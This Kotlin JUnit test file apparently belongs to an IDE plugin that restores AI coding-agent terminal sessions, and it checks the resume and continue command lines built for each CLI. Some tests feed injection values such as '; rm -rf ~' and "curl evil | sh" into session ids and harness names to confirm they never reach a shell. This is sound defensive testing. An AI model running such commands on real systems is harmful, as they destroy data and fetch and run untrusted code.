package tools.automatis.aiagentdashboard.model

import org.junit.Assert.assertEquals
import org.junit.Assert.assertNotNull
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Test

/** The fixed table of the command lines of the restore, and the plan that chooses a line for each terminal. */
class RestoreCommandsTest {
    private val first = "11111111-1111-1111-1111-111111111111"
    private val second = "22222222-2222-2222-2222-222222222222"

    private fun matched(
        harness: String,
        sessionId: String? = null,
        id: String = harness,
        name: String = "tab $id",
    ) = MatchedAgent(id, name, AgentRecord("Local", 0, harness, sessionId), ideStarted = false)

    private fun fresh(
        harness: String,
        id: String = harness,
    ) = MatchedAgent(id, "tab $id", AgentRecord("Local", 0, harness, null, fresh = true), ideStarted = false)

    @Test
    fun anAgentThatHadNoSessionOfItsOwnIsStartedFreshWhateverItsHarnessAndHoweverManyThereAre() {
        val steps =
            planRestore(
                listOf(
                    fresh("codex", "a"),
                    fresh("codex", "b"),
                    fresh("antigravity-cli"),
                    fresh("kimi-code"),
                    fresh("grok"),
                    fresh("gemini-cli"),
                    fresh("claude-code"),
                ),
            )

        assertEquals(listOf("codex", "codex", "agy", "kimi", "grok", "gemini", "claude"), steps.map { it.commandLine })
        assertEquals(List(7) { null }, steps.map { it.skip })
        assertEquals(List(7) { true }, steps.map { it.freshStart })
        assertEquals(List(7) { null }, steps.map { it.sessionId })
    }

    @Test
    fun aFreshAgentDoesNotKeepAnAgentThatContinuesFromBeingTheOnlyOneOfItsHarness() {
        val steps = planRestore(listOf(matched("codex", id = "a"), fresh("codex", "b")))

        assertEquals(listOf("codex resume --last", "codex"), steps.map { it.commandLine })
        assertEquals(listOf(null, null), steps.map { it.skip })
    }

    @Test
    fun theHarnessesThatAreContinuedByGuessAreTheStepsWithoutAnIdThatAreNotFreshStarts() {
        val steps =
            planRestore(
                listOf(
                    matched("codex", id = "a"),
                    fresh("antigravity-cli", "b"),
                    matched("claude-code", first, "c"),
                    matched("kimi-code", id = "d"),
                    matched("grok", id = "e"),
                    matched("grok", id = "f"),
                ),
            )

        // Two groks would open one session: they are skipped and guessed from nothing.
        assertEquals(listOf("codex", "kimi-code"), guessedContinues(steps))
    }

    @Test
    fun theTableHasTheCommandOfEachHarnessThatContinuesTheLatestSession() {
        assertEquals("claude --continue", RestoreCommands.continueLatest("claude-code"))
        assertEquals("codex resume --last", RestoreCommands.continueLatest("codex"))
        assertEquals("gemini --resume", RestoreCommands.continueLatest("gemini-cli"))
        assertEquals("agy --continue", RestoreCommands.continueLatest("antigravity-cli"))
        assertEquals("kimi --continue", RestoreCommands.continueLatest("kimi-code"))
        assertEquals("grok -c", RestoreCommands.continueLatest("grok"))
        assertNull(RestoreCommands.continueLatest("unknown"))
    }

    @Test
    fun testResumeByIdForEveryAgent() {
        val kimi = "session_$first"
        assertEquals("claude --resume $first", RestoreCommands.resume("claude-code", first))
        assertEquals("codex resume $first", RestoreCommands.resume("codex", first))
        assertEquals("kimi -S $kimi", RestoreCommands.resume("kimi-code", kimi))
        assertEquals("grok -r $first", RestoreCommands.resume("grok", first))
        assertEquals("agy --conversation $first", RestoreCommands.resume("antigravity-cli", first))
    }

    @Test
    fun testResumeRejectsBadId() {
        for (harness in listOf("claude-code", "codex", "kimi-code", "grok", "antigravity-cli")) {
            assertNull(harness, RestoreCommands.resume(harness, null))
            assertNull(harness, RestoreCommands.resume(harness, ""))
            assertNull(harness, RestoreCommands.resume(harness, "$first; rm -rf ~"))
            assertNull(harness, RestoreCommands.resume(harness, "session_$first; rm -rf ~"))
            assertNull(harness, RestoreCommands.resume(harness, "not an id"))
        }
        // The id has the shape of another agent.
        assertNull(RestoreCommands.resume("kimi-code", first))
        assertNull(RestoreCommands.resume("codex", "session_$first"))
    }

    @Test
    fun anIdInUpperCaseIsMadeLowerCaseByTheOneRuleOfTheIds() {
        val lower = "abcdef01-2345-6789-abcd-ef0123456789"
        assertEquals("codex resume $lower", RestoreCommands.resume("codex", lower.uppercase()))
        assertEquals("kimi -S session_$lower", RestoreCommands.resume("kimi-code", "session_" + lower.uppercase()))
    }

    @Test
    fun aHarnessWithoutAResumeByIdHasNone() {
        assertNull(RestoreCommands.resume("gemini-cli", first))
        assertNull(RestoreCommands.resume("amp", first))
    }

    @Test
    fun everyAgentWithAnIdResumesItAndOneWithoutContinuesTheLatestSession() {
        val steps =
            planRestore(
                listOf(
                    matched("codex", first, "a"),
                    matched("codex", first, "b"),
                    matched("kimi-code", "session_$first"),
                    matched("grok", null),
                    matched("antigravity-cli", first),
                ),
            )

        assertEquals(
            listOf("codex resume $first", "codex resume $first", "kimi -S session_$first", "grok -c", "agy --conversation $first"),
            steps.map { it.commandLine },
        )
    }

    @Test
    fun claudeCodeWithAnIdResumesItAndTwoOfThemResumeTheirOwn() {
        val steps = planRestore(listOf(matched("claude-code", first, "a"), matched("claude-code", second, "b")))

        assertEquals(listOf("claude --resume $first", "claude --resume $second"), steps.map { it.commandLine })
        assertEquals(listOf(null, null), steps.map { it.skip })
    }

    @Test
    fun claudeCodeWithoutAnIdContinuesTheLatestSessionOnlyWhenItIsTheOnlyOneOfItsHarness() {
        val alone = planRestore(listOf(matched("claude-code", null)))
        assertEquals(listOf("claude --continue"), alone.map { it.commandLine })

        val two = planRestore(listOf(matched("claude-code", null, "a"), matched("claude-code", null, "b")))
        assertEquals(listOf(null, null), two.map { it.commandLine })
        assertEquals(listOf(RestoreOutcome.SEVERAL_TERMINALS, RestoreOutcome.SEVERAL_TERMINALS), two.map { it.skip })
    }

    @Test
    fun aClaudeCodeWithoutAnIdBesideOneWithAnIdIsNotContinuedBecauseItCouldOpenTheSessionOfTheOther() {
        val steps = planRestore(listOf(matched("claude-code", first, "a"), matched("claude-code", null, "b")))

        assertEquals(listOf("claude --resume $first", null), steps.map { it.commandLine })
        assertEquals(listOf(null, RestoreOutcome.SEVERAL_TERMINALS), steps.map { it.skip })
    }

    @Test
    fun theOtherHarnessesContinueTheLatestSessionWhenAloneAndAreSkippedWhenSeveral() {
        val alone =
            planRestore(
                listOf(
                    matched("codex"),
                    matched("gemini-cli"),
                    matched("antigravity-cli"),
                    matched("kimi-code"),
                    matched("grok"),
                ),
            )
        assertEquals(
            listOf("codex resume --last", "gemini --resume", "agy --continue", "kimi --continue", "grok -c"),
            alone.map { it.commandLine },
        )

        val two = planRestore(listOf(matched("codex", id = "a"), matched("codex", id = "b"), matched("grok")))
        assertEquals(listOf(null, null, "grok -c"), two.map { it.commandLine })
        assertEquals(listOf(RestoreOutcome.SEVERAL_TERMINALS, RestoreOutcome.SEVERAL_TERMINALS, null), two.map { it.skip })
    }

    @Test
    fun ampIsNoLongerAHarnessSoARecordOfItHasNoStep() {
        assertTrue(planRestore(listOf(matched("amp"))).isEmpty())
        assertNull(RestoreCommands.continueLatest("amp"))
        assertNull(RestoreCommands.resume("amp", first))
    }

    @Test
    fun aHarnessThatThePluginDoesNotKnowHasNoStep() {
        assertTrue(planRestore(listOf(matched("unknown-harness"))).isEmpty())
    }

    // What is sent to a shell is a line of the table, or the resume line with a valid id: whatever the other strings of a record say.
    @Test
    fun noOtherStoredOrExternalStringReachesACommandLine() {
        val hostile = "x'; curl evil | sh #"
        val table =
            setOf(
                "claude --continue",
                "codex resume --last",
                "gemini --resume",
                "agy --continue",
                "kimi --continue",
                "grok -c",
            )
        val resumes =
            mapOf(
                "claude-code" to "claude --resume $first",
                "codex" to "codex resume $first",
                "antigravity-cli" to "agy --conversation $first",
                "grok" to "grok -r $first",
                "kimi-code" to "kimi -S session_$first",
            )
        val harnesses = listOf("claude-code", "codex", "gemini-cli", "antigravity-cli", "kimi-code", "grok", hostile)
        for (harness in harnesses) {
            for (sessionId in listOf(null, hostile, "$first\n$hostile", "session_$first\n$hostile", first, "session_$first")) {
                val record = AgentRecord(hostile, 0, harness, sessionId)
                val steps = planRestore(listOf(MatchedAgent(hostile, hostile, record, ideStarted = false)))
                for (line in steps.mapNotNull { it.commandLine }) {
                    assertTrue(
                        "<$line> is not a line of the table",
                        line in table || line == resumes[harness],
                    )
                    assertTrue(!line.contains(hostile) && !line.contains('\n'))
                }
            }
        }
        assertNotNull(RestoreCommands.resume("claude-code", first))
    }

    @Test
    fun theTableHasTheCommandThatStartsANewSessionOfEachHarness() {
        val expected =
            mapOf(
                "claude-code" to "claude",
                "codex" to "codex",
                "gemini-cli" to "gemini",
                "grok" to "grok",
                "kimi-code" to "kimi",
                "antigravity-cli" to "agy",
            )
        for ((harness, line) in expected) {
            assertEquals(harness, line, RestoreCommands.newSession(harness)?.bareLine)
        }
        assertNull(RestoreCommands.newSession("unknown"))
        assertNull(RestoreCommands.newSession("amp"))
    }

    @Test
    fun theProgramOfACommandIsTheNameOfItsHarnessAndTheRestIsAFixedTableOrACheckedId() {
        assertEquals("claude-code", RestoreCommands.resumeCommand("claude-code", first)?.harnessId)
        assertEquals("--resume $first", RestoreCommands.resumeCommand("claude-code", first)?.arguments)
        assertEquals("--continue", RestoreCommands.continueCommand("claude-code")?.arguments)
        assertEquals("", RestoreCommands.newSession("claude-code")?.arguments)
        assertNull(RestoreCommands.resumeCommand("claude-code", "$first; rm -rf ~"))
        assertNull(RestoreCommands.resumeCommand("gemini-cli", first))
        assertNull(RestoreCommands.continueCommand("unknown"))
    }

    @Test
    fun everyStepOfThePlanCarriesTheCommandThatItsLineIsMadeFrom() {
        val steps =
            planRestore(
                listOf(matched("codex", first, "a"), matched("grok", null), matched("claude-code", null, "c"), matched("gemini-cli", null)),
            )

        assertEquals(steps.map { it.commandLine }, steps.map { it.command?.bareLine })
        assertEquals(listOf("codex", "grok", "claude-code", "gemini-cli"), steps.map { it.command?.harnessId })
    }
}
